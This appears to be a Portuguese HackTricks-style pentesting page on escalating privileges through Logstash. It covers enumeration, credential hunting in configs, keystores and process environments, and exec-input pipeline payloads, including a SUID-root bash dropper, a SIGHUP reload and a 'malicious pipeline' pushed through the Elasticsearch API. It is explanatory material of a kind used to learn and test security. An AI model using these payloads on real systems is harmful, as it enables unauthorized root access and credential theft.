# Escalação de privilégios do Logstash

{{#include ../../banners/hacktricks-training.md}}

## Logstash

O Logstash é usado para **coletar, transformar e encaminhar logs** por meio de um sistema conhecido como **pipelines**. Esses pipelines são compostos por etapas de **entrada**, **filtro** e **saída**.<sup>[[4]](#references)</sup> Um aspecto interessante surge quando o Logstash é executado em uma máquina comprometida.

### Configuração do pipeline

Em instalações de pacotes Debian e RPM, os pipelines são configurados por meio de **/etc/logstash/pipelines.yml**, que lista os locais das configurações dos pipelines; outras distribuições colocam `pipelines.yml` no diretório `path.settings` do Logstash.<sup>[[5]](#references)[[6]](#references)</sup>

```yaml
# Define your pipelines here. Multiple pipelines can be defined.
# For details on multiple pipelines, refer to the documentation:
# https://www.elastic.co/guide/en/logstash/current/multiple-pipelines.html

- pipeline.id: main
  path.config: "/etc/logstash/conf.d/*.conf"
- pipeline.id: example
  path.config: "/usr/share/logstash/pipeline/1*.conf"
  pipeline.workers: 6
```

Este arquivo revela onde estão localizados os arquivos **.conf** que contêm configurações de pipeline. Ao usar um **Elasticsearch output**, inspecione as configurações `user`/`password`, `cloud_auth` ou `api_key`; os privilégios efetivos da conta dependem do Elasticsearch. Um glob em `path.config` carrega todos os arquivos correspondentes para esse pipeline.<sup>[[6]](#references)[[7]](#references)[[11]](#references)</sup>

Se o Logstash for iniciado com `-f <directory>` em vez de `pipelines.yml`, `-f` tem precedência e **todos os arquivos dentro desse diretório são concatenados em ordem lexicográfica e analisados como uma única configuração**.<sup>[[6]](#references)[[7]](#references)</sup> Isso cria 2 implicações ofensivas:

- Um arquivo colocado como `000-input.conf` ou `zzz-output.conf` pode alterar a forma como o pipeline final é montado
- Um arquivo malformado pode fazer a configuração combinada falhar na validação; durante o recarregamento, o Logstash mantém o pipeline anterior, portanto valide os payloads antes de confiar no auto-reload.<sup>[[1]](#references)</sup>

### Enumeração rápida em um host comprometido

Em uma máquina com o Logstash instalado, inspecione rapidamente:

```bash
ps aux | grep -i logstash
systemctl cat logstash 2>/dev/null
cat /etc/logstash/pipelines.yml 2>/dev/null
cat /etc/logstash/logstash.yml 2>/dev/null
find /etc/logstash /usr/share/logstash -maxdepth 3 -type f \( -name '*.conf' -o -name 'logstash.yml' -o -name 'pipelines.yml' \) -ls
rg -n --hidden -S 'password|passwd|api[_-]?key|cloud_auth|ssl_keystore_password|truststore_password|user\s*=>|hosts\s*=>' /etc/logstash /usr/share/logstash 2>/dev/null
```

Verifique também se a API de monitoramento local está acessível. Por padrão, ela escuta em **127.0.0.1:9600**, o que geralmente basta após obter acesso ao host.<sup>[[8]](#references)</sup>

```bash
curl -s http://127.0.0.1:9600/?pretty
curl -s http://127.0.0.1:9600/_node/pipelines?pretty
curl -s http://127.0.0.1:9600/_node/stats/pipelines?pretty
```

Esses endpoints expõem IDs e configurações de pipeline, métricas de runtime e contadores de sucesso/falha de recarga de configuração, ajudando a confirmar se uma alteração foi aceita.<sup>[[8]](#references)[[17]](#references)[[18]](#references)</sup>

Se uma credencial recuperada tiver como alvo o **Elasticsearch**, consulte [esta outra página sobre Elasticsearch](../../network-services-pentesting/9200-pentesting-elasticsearch.md).

### File input alimentando um command output dinâmico

Uma configuração de pipeline pode ser somente leitura para o usuário atual, enquanto seu [input de arquivo](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-file) monitora um caminho no qual o usuário pode gravar. Siga o pipeline carregado desde esse input, passando por qualquer [captura de campo do Grok](https://www.elastic.co/docs/reference/logstash/plugins/plugins-filters-grok), até um [output exec](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-exec). O output exec passa seu `command` por um shell e substitui valores `%{field}` sem sanitizar metacaracteres do shell. Um caminho de input gravável só é uma pista para elevação de privilégios se o serviço em execução tiver uma identidade com mais privilégios, se o arquivo do usuário puder realmente entrar no input monitorado, se os filtros e as condições do output encaminharem seu conteúdo para o campo de comando e se esse plugin de output estiver instalado e ativo. Verifique separadamente as permissões de busca/gravação do diretório, o estado de rastreamento do file input e a conta efetiva do serviço; não grave um evento de teste nem invoque o output durante a enumeração passiva.

### Elevação de privilégios via pipelines graváveis

Para tentar elevar privilégios, primeiro identifique o usuário sob o qual o serviço Logstash está realmente em execução; não presuma que seja root ou o usuário **logstash**. Atenda a **um** destes critérios:

- Ter **acesso de gravação** a um arquivo de pipeline **.conf** **ou**
- O arquivo **/etc/logstash/pipelines.yml** usar um curinga, e você poder gravar na pasta de destino.<sup>[[6]](#references)[[7]](#references)</sup>

Além disso, **uma** destas condições deve ser atendida:

- Capacidade de reiniciar o serviço Logstash **ou**
- O arquivo **/etc/logstash/logstash.yml** ter **config.reload.automatic: true** definido.<sup>[[1]](#references)[[15]](#references)</sup>

Dado um curinga na configuração, criar um arquivo que corresponda a esse curinga permite a execução de comandos.<sup>[[7]](#references)[[9]](#references)</sup> Por exemplo:

```bash
input {
  exec {
    command => "whoami"
    interval => 120
  }
}

output {
  file {
    path => "/tmp/output.log"
    codec => rubydebug
  }
}
```

Aqui, **intervalo** determina a frequência de execução em segundos. No exemplo, o comando **whoami** é executado a cada 120 segundos, com a saída direcionada para **/tmp/output.log**.<sup>[[9]](#references)</sup>

Com **config.reload.automatic: true** em **/etc/logstash/logstash.yml**, o Logstash detectará e aplicará automaticamente as configurações de pipeline novas ou modificadas, sem precisar reiniciar.<sup>[[1]](#references)[[15]](#references)</sup> Se não houver um curinga, ainda é possível modificar as configurações existentes, mas recomenda-se cautela para evitar interrupções.

### Payloads de pipeline mais confiáveis

O plugin de entrada `exec` ainda funciona nas versões atuais e exige um `interval` ou um `schedule`. Ele executa por meio de um **fork** da JVM do Logstash; portanto, se houver pouca memória disponível, seu payload poderá falhar com `ENOMEM` em vez de ser executado silenciosamente.<sup>[[9]](#references)</sup>

Quando o serviço tem privilégios suficientes para criar um arquivo SUID pertencente ao root, um payload prático de escalada de privilégios é aquele que deixa um artefato persistente:

```bash
input {
  exec {
    command => "cp /bin/bash /tmp/logroot && chown root:root /tmp/logroot && chmod 4755 /tmp/logroot"
    interval => 300
  }
}
output {
  null {}
}
```

Se você não tiver permissões para reiniciar, mas puder enviar sinais ao processo, o Logstash também oferece suporte a um recarregamento acionado por **SIGHUP** em sistemas semelhantes ao Unix:<sup>[[1]](#references)</sup>

```bash
kill -SIGHUP $(pgrep -f logstash)
```

Esteja ciente de que nem todo plugin permite recarregamento. Por exemplo, a entrada **stdin** impede o recarregamento automático, então não presuma que `config.reload.automatic` sempre aplicará suas alterações.<sup>[[1]](#references)</sup>

### Roubo de segredos do Logstash

Antes de se concentrar apenas na execução de código, colete os dados aos quais o Logstash já tem acesso:

- Credenciais podem aparecer em saídas `elasticsearch {}`, URLs/configurações de `http_poller`, entradas JDBC ou configurações relacionadas à cloud; esses plugins expõem campos de credenciais que vale a pena procurar.<sup>[[11]](#references)[[12]](#references)[[13]](#references)</sup>
- Configurações seguras podem estar em **`/etc/logstash/logstash.keystore`** ou em outro diretório `path.settings`.<sup>[[5]](#references)[[10]](#references)</sup>
- A senha do keystore pode ser fornecida por meio de **`LOGSTASH_KEYSTORE_PASS`**, e instalações RPM/DEB carregam as variáveis de ambiente do serviço de **`/etc/sysconfig/logstash`**.<sup>[[10]](#references)</sup>
- A expansão de variáveis de ambiente com `${VAR}` é resolvida na inicialização do Logstash, então vale a pena inspecionar o ambiente do serviço.<sup>[[14]](#references)</sup>

Verificações úteis:

```bash
ls -l /etc/logstash /etc/logstash/logstash.keystore 2>/dev/null
strings /etc/logstash/conf.d/*.conf 2>/dev/null | head
tr '\0' '\n' < /proc/$(pgrep -o -f logstash)/environ 2>/dev/null | sort
cat /etc/sysconfig/logstash 2>/dev/null
journalctl -u logstash --no-pager 2>/dev/null | tail -n 200
ls -lah /var/log/logstash 2>/dev/null
```

Isso também vale a pena verificar porque **CVE-2023-46672** mostrou que, em circunstâncias específicas, o Logstash registrava informações confidenciais em seus logs, incluindo segredos armazenados em seu keystore e referenciados na configuração; revise logs antigos do Logstash e entradas do `journald` se essas circunstâncias puderem se aplicar.<sup>[[3]](#references)</sup>

### Abuso do gerenciamento centralizado de pipelines

Em alguns ambientes, o host **não** depende de arquivos `.conf` locais. Se **`xpack.management.enabled: true`** estiver configurado, o Logstash pode buscar pipelines gerenciados centralmente no Elasticsearch/Kibana e, após a ativação desse modo, as configurações locais de pipeline deixam de ser a fonte da verdade.<sup>[[2]](#references)</sup>

Isso significa um caminho de ataque diferente:

1. Recupere as credenciais do Elastic nas configurações locais do Logstash, no keystore ou nos logs.<sup>[[3]](#references)[[10]](#references)</sup>
2. Verifique se a conta tem o privilégio de cluster **`manage_logstash_pipelines`**.<sup>[[16]](#references)</sup>
3. Crie ou substitua um pipeline gerenciado centralmente para que o host do Logstash execute seu payload no próximo intervalo de consulta.<sup>[[2]](#references)[[16]](#references)</sup>

A API do Elasticsearch usada para esse recurso é:<sup>[[16]](#references)</sup>

```bash
curl -X PUT http://ELASTIC:9200/_logstash/pipeline/pwned \
  -H 'Content-Type: application/json' \
  -u user:password \
  -d '{
    "description": "malicious pipeline",
    "last_modified": "2026-01-02T02:50:51.250Z",
    "username": "user",
    "pipeline": "input { exec { command => \"id > /tmp/.ls-rce\" interval => 120 } } output { null {} }",
    "pipeline_metadata": {"type": "logstash_pipeline", "version": "1"},
    "pipeline_settings": {
      "pipeline.workers": 1,
      "pipeline.batch.size": 1,
      "pipeline.batch.delay": 50,
      "queue.type": "memory",
      "queue.max_bytes": "1gb",
      "queue.checkpoint.writes": 1024
    }
  }'
```

Isso é especialmente útil quando os arquivos locais são somente leitura, mas o Logstash já está configurado para buscar pipelines remotamente.<sup>[[2]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Elastic Docs: Recarregando o arquivo de configuração](https://www.elastic.co/guide/en/logstash/8.19/reloading-config.html)
- [2] [Elastic Docs: Configurando o gerenciamento centralizado de pipelines](https://www.elastic.co/guide/en/logstash/8.19/configuring-centralized-pipelines.html)
- [3] [Atualização de segurança do Logstash 8.11.1 (ESA-2023-26) - CVE-2023-46672](https://discuss.elastic.co/t/logstash-8-11-1-security-update-esa-2023-26/347191)
- [4] [Elastic Docs: Criando um pipeline do Logstash](https://www.elastic.co/docs/reference/logstash/creating-logstash-pipeline)
- [5] [Elastic Docs: Estrutura de diretórios do Logstash](https://www.elastic.co/docs/reference/logstash/dir-layout)
- [6] [Elastic Docs: Vários pipelines](https://www.elastic.co/docs/reference/logstash/multiple-pipelines)
- [7] [Elastic Docs: Executando o Logstash pela linha de comando](https://www.elastic.co/docs/reference/logstash/running-logstash-command-line)
- [8] [Elastic Docs: Monitorando o Logstash com APIs](https://www.elastic.co/docs/reference/logstash/monitoring-logstash)
- [9] [Elastic Docs: Plugin de entrada Exec](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-exec)
- [10] [Elastic Docs: Keystore de secrets para configurações seguras](https://www.elastic.co/docs/reference/logstash/keystore)
- [11] [Elastic Docs: Plugin de saída Elasticsearch](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-elasticsearch)
- [12] [Elastic Docs: Plugin de entrada Http_poller](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-http_poller)
- [13] [Elastic Docs: Plugin de entrada Jdbc](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-jdbc)
- [14] [Elastic Docs: Usando variáveis de ambiente](https://www.elastic.co/docs/reference/logstash/environment-variables)
- [15] [Elastic Docs: logstash.yml](https://www.elastic.co/docs/reference/logstash/logstash-settings-file)
- [16] [API do Elasticsearch: Criar ou atualizar um pipeline do Logstash](https://www.elastic.co/docs/api/doc/elasticsearch/operation/operation-logstash-put-pipeline)
- [17] [API do Logstash: Obter configurações dos pipelines](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodeinfopipelines)
- [18] [API do Logstash: Obter estatísticas dos pipelines](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodestatspipelines)

{{#include ../../banners/hacktricks-training.md}}
